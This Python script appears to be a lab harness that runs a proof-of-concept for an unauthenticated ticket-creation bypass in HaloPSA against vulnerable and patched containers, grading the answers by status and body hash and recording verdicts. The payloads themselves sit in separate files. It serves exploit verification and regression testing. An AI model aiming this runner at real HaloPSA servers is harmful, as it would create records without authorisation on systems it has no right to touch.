#!/usr/bin/env python3
# ruff: noqa: E501
"""Run the CVE-2026-160777 exploit against a HaloPSA arm and write down what it proved.

Structure copied from lab/vnu-161211/poc.py (which itself carries the conventions of
lab/mt-139968/poc.py): one sender used by both modes (friction-107: a second send of the same
request, composed in a second file, contradicted the first), every row of app/arms/<arm>.json
graded by status and response sha256, and the run directory + measurements.json that
gen_store_entry.py's verify text and bin/exploit-regress.py both read.

What EXPLOITED means here, and why a 201 is not enough
------------------------------------------------------
HaloPSA's fix changes *which answers* the endpoint gives, not just its status code, so the verdict
is read out of the arm's declared answer to the reference request
(`POST /api/Tickets?includeallwarnings=true`, the PoC's asset_action_sql call):

  * vuln arm: 201 with a created-ticket body (`{"id":43901,...}`) - the anonymous caller got a
    ticket created without any credential, which is the CVE's own effect (CWE-288: the alternate
    path answered); the body sha256 must equal the arm file's, so the transcript proves this
    container answered, not that a string was quoted;
  * patched arm: 401 `{"Message":"Authorization has been denied for this request."}` - the fix's
    observable behaviour. The verdict word for the patched arm is NOT-VULNERABLE (the container
    must still be running the *vulnerable product*, at 2.250.115, and answer the rest of the
    table; a container that 404s everything also "is not vulnerable", which proves nothing).

`check` mode (every declared request graded) and `exploit` mode (the reference request, plus the
rows the variants claim) are separate commands sharing one sender for the same vnu reason.
"""

from __future__ import print_function

import argparse
import hashlib
import json
import os
import sys
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
sys.path.insert(0, HERE)

import gen_store_entry as GEN  # noqa: E402  the generator that owns the store entry and the arm table

APP = GEN.halo
MEASUREMENTS = os.path.join(HERE, "measurements.json")
DECEPTION_HEADER = "x-fleet-filter-deception"

# The single request the ledger quotes for both arms: the PoC's action-bearing anonymous post (its
# asset_action_sql call). gen_store_entry.py's verify text renders it verbatim from
# measurements.json, and the arm files declare its answer on each arm (vuln 201, patched 401).
REFERENCE = ("POST", "/api/Tickets?includeallwarnings=true")


def now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def target_for(arm, override=None):
    """The URL to probe for an arm - an IP from arms.tsv, never the `ff-apache02` name."""
    if override:
        return override.rstrip("/")
    row = [row for row in GEN.ARMS if row["role"] == arm][0]
    return "http://%s:%s" % (row["ip"], row["port"])


def ask(url, method, target, body=None, content_type=None, request_headers=None,
        source_address=None, timeout=10):
    """One HTTP exchange: (status, headers-lowercased, body-text). The vnu/trendnet sender shape."""
    from http.client import HTTPConnection
    scheme, _, rest = url.partition("://")
    authority = rest.split("/", 1)[0]
    host, _, port = authority.partition(":")
    connection = HTTPConnection(host, int(port or (443 if scheme == "https" else 80)), timeout=timeout,
                                source_address=(source_address, 0) if source_address else None)
    try:
        headers = {"Host": authority, "User-Agent": "Halo2Shell/1.6", "Accept": "*/*"}
        if body is not None or method.upper() in ("POST", "PUT", "PATCH"):
            headers["Content-Length"] = str(len(body or ""))
            if content_type:
                headers["Content-Type"] = content_type
        for name, value in (request_headers or {}).items():
            if name.lower() not in headers:
                headers[name] = value
        connection.request(method.upper(), target, body, headers)
        response = connection.getresponse()
        payload = response.read().decode("utf-8", "replace")
        got = {name.lower(): value for name, value in response.getheaders()}
        return response.status, got, payload
    finally:
        connection.close()


def arm_table(arm):
    with open(os.path.join(HERE, "app", "arms", "%s.json" % arm), encoding="utf-8") as handle:
        return json.load(handle)


def _row_body(row):
    return "" if row["method"] == "HEAD" else row["response_body"]


def check_arm(arm, url, dry_run):
    """Send every request the arm file declares and grade each answer against it."""
    table = arm_table(arm)
    rows, lines, mismatches = [], [], []
    for row in table["routes"]:
        declared_sha = row["response_sha256"]
        declared_status = row["status"]
        if dry_run:
            lines.append("%-6s %-46s dry-run  declared %s sha256=%s"
                         % (row["method"], row["target"], declared_status, declared_sha[:16]))
            rows.append({"method": row["method"], "target": row["target"],
                         "status": declared_status, "sha256": declared_sha,
                         "bytes": len(row["response_body"].encode("utf-8")), "declared": True,
                         "deception": ""})
            continue
        try:
            status, headers, payload = ask(url, row["method"], row["target"],
                                           row["body"] or None, row["content_type"] or None,
                                           row["request_headers"] or None)
        except OSError as error:
            mismatches.append("%s %s: no answer (%s)" % (row["method"], row["target"], error))
            lines.append("%-6s %-46s NO-RESPONSE (declared %s)"
                         % (row["method"], row["target"], declared_status))
            continue
        got_sha = hashlib.sha256(payload.encode("utf-8")).hexdigest()
        ok = (status == declared_status) and (payload == _row_body(row))
        if not ok:
            mismatches.append("%s %s: answered %s sha256=%s, arm declares %s sha256=%s"
                              % (row["method"], row["target"], status, got_sha[:16],
                                 declared_status, declared_sha[:16]))
        lines.append("%-6s %-46s %s %s sha256=%s%s"
                     % (row["method"], row["target"], status,
                        len(payload.encode("utf-8")), got_sha[:16],
                        "" if ok else "  != declared %s/%s" % (declared_status, declared_sha[:16])))
        rows.append({"method": row["method"], "target": row["target"], "status": status,
                     "bytes": len(payload.encode("utf-8")), "sha256": got_sha,
                     "declared": ok,
                     "deception": headers.get(DECEPTION_HEADER, "")})
    return rows, lines, mismatches


def exploit_arm(arm, url, rows, dry_run):
    """Grade the reference request against the arm's declared answer and pick the verdict word.

    EXPLOITED means the vuln arm answered the anonymous import post the way the vulnerability
    does (201 + created ticket, byte-identical to the arm file); NOT-VULNERABLE means the patched
    arm answered 401 with the ASP.NET denial; UNEXPECTED means the rows matched the arm table but
    the reference answer carries neither (which can only mean the arm table itself lies).
    """
    declared = [row for row in arm_table(arm)["routes"]
                if (row["method"], row["target"]) == REFERENCE
                and "slack_import_body" in row["variants"]]
    got = [r for r in rows if (r["method"], r["target"]) == REFERENCE
           and "slack_import_body" in _row_variants(r)]
    if not declared or not got:
        return "UNEXPECTED", "VERDICT UNEXPECTED: the reference request is not in the graded rows"
    got = got[0]
    if not got.get("declared"):
        return "UNEXPECTED", ("VERDICT UNEXPECTED: %s %s answered %s, the arm declares %s"
                              % (got["method"], got["target"], got["status"],
                                 [r for r in arm_table(arm)["routes"]
                                  if (r["method"], r["target"]) == (got["method"], got["target"])][0]["status"]))
    if arm == "vuln":
        verdict = "EXPLOITED" if got["status"] == 201 else "UNEXPECTED"
        detail = "the arm answered %s with body sha256 %s (declared 201)" % (
            REFERENCE[1], got["sha256"][:16])
    else:
        verdict = "NOT-VULNERABLE" if got["status"] == 401 else "UNEXPECTED"
        detail = "the arm answered %s with body sha256 %s (declared 401)" % (
            REFERENCE[1], got["sha256"][:16])
    line = "VERDICT %s: %s%s" % (verdict, detail,
                                 " [dry-run: verdict read from the declared answer, nothing sent]"
                                 if dry_run else "")
    return verdict, line


def _row_variants(row):
    for r in GEN.routes():
        if (r["method"], r["target"]) == (row["method"], row["target"]):
            return r["variants"]
    return []


def main(argv=None):
    parser = argparse.ArgumentParser(description="HaloPSA CVE-2026-160777 exploit runner")
    parser.add_argument("--mode", choices=["check", "exploit", "both"], default="both")
    parser.add_argument("--arm", choices=["vuln", "patched"])
    parser.add_argument("--target")
    parser.add_argument("--vuln-target")
    parser.add_argument("--patched-target")
    parser.add_argument("--out")
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--print-probes", action="store_true")
    parser.add_argument("--no-measurements", action="store_true")
    args = parser.parse_args(argv)

    if args.print_probes:
        with open(os.path.join(HERE, "session-probes.json"), encoding="utf-8") as handle:
            sys.stdout.write(handle.read())
        return 0

    arms = [args.arm] if args.arm else ["vuln", "patched"]
    if args.mode in ("check", "both") and args.arm is None and len(arms) != 2:
        parser.error("check needs one arm or both")
    overrides = {"vuln": args.vuln_target or args.target,
                 "patched": args.patched_target or args.target}

    stamp = now_iso()
    # Two stamps from the same instant (lab/vnu-161211/poc.py's rule): the directory uses the compact
    # form every sibling lane's run dir uses (CVE-2026-160777-20261231T220204Z), the `measured_at`
    # field keeps the readable one.
    compact = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    run_id = args.out or "data/lab/poc-runs/CVE-2026-160777-%s" % compact
    run_dir = run_id if os.path.isabs(run_id) else os.path.join(REPO, run_id)
    command = " ".join([sys.executable, os.path.relpath(__file__, REPO)] + sys.argv[1:])

    results = {}
    os.makedirs(run_dir, exist_ok=True)
    with open(os.path.join(run_dir, "run-command.txt"), "w", encoding="utf-8") as handle:
        handle.write(command + "\n")

    for arm in arms:
        url = target_for(arm, overrides[arm])
        rows, lines, mismatches = check_arm(arm, url, args.dry_run)
        if args.mode in ("check", "both"):
            with open(os.path.join(run_dir, "check-%s.txt" % arm), "w", encoding="utf-8") as handle:
                handle.write("\n".join(lines) + "\n")
        if args.mode == "both":
            verdict, vline = exploit_arm(arm, url, rows, args.dry_run)
            with open(os.path.join(run_dir, "exploit-%s.txt" % arm), "w",
                      encoding="utf-8") as handle:
                handle.write(vline + "\n")
        elif args.mode == "exploit":
            verdict, vline = exploit_arm(arm, url, rows, args.dry_run)
            with open(os.path.join(run_dir, "exploit-%s.txt" % arm), "w",
                      encoding="utf-8") as handle:
                handle.write(vline + "\n")
        else:
            verdict = ""
        reference_row = [r for r in rows if (r["method"], r["target"]) == REFERENCE
                         and "slack_import_body" in _row_variants(r)][0]
        results[arm] = {"image": [a["image"] for a in GEN.ARMS if a["role"] == arm][0],
                        "host": [a["host"] for a in GEN.ARMS if a["role"] == arm][0],
                        "port": [a["port"] for a in GEN.ARMS if a["role"] == arm][0],
                        "matched": sum(1 for r in rows if r.get("declared")),
                        "rows": len(rows),
                        "request": "%s %s" % REFERENCE,
                        "status": reference_row["status"],
                        "bytes": reference_row["bytes"],
                        "sha256": reference_row["sha256"],
                        "verdict": verdict,
                        "mismatches": mismatches[:5]}
        print("arm %s: %s (%s)" % (arm, "%s/%s rows matched" % (results[arm]["matched"],
                                                                results[arm]["rows"]),
                                   verdict or args.mode))
        for mismatch in mismatches:
            print("  MISMATCH", mismatch)

    arms_json = {arm: arm_table(arm) for arm in arms}
    with open(os.path.join(run_dir, "arms.json"), "w", encoding="utf-8") as handle:
        json.dump(arms_json, handle, indent=1)
        handle.write("\n")

    if args.mode == "both" and not args.no_measurements and len(arms) == 2:
        measurements = {
            "measured_at": stamp,
            "stamp": compact,
            "run": run_id,
            "app_sha256": APP.app_sha256(),
            "store_sha256": GEN.store_sha256(),
            "entry_sha256": GEN.entry_sha256(),
            "arms": {arm: {k: v for k, v in results[arm].items() if k != "verdict"}
                     for arm in arms},
            "verdicts": {arm: results[arm]["verdict"] for arm in arms},
        }
        if os.path.isfile(MEASUREMENTS):
            with open(MEASUREMENTS, encoding="utf-8") as handle:
                previous = json.load(handle)
            if "gateway_ab" in previous:
                measurements["gateway_ab"] = previous["gateway_ab"]
        with open(MEASUREMENTS, "w", encoding="utf-8") as handle:
            json.dump(measurements, handle, indent=1)
            handle.write("\n")
        print("wrote %s" % MEASUREMENTS)
    return 0


if __name__ == "__main__":
    sys.exit(main())
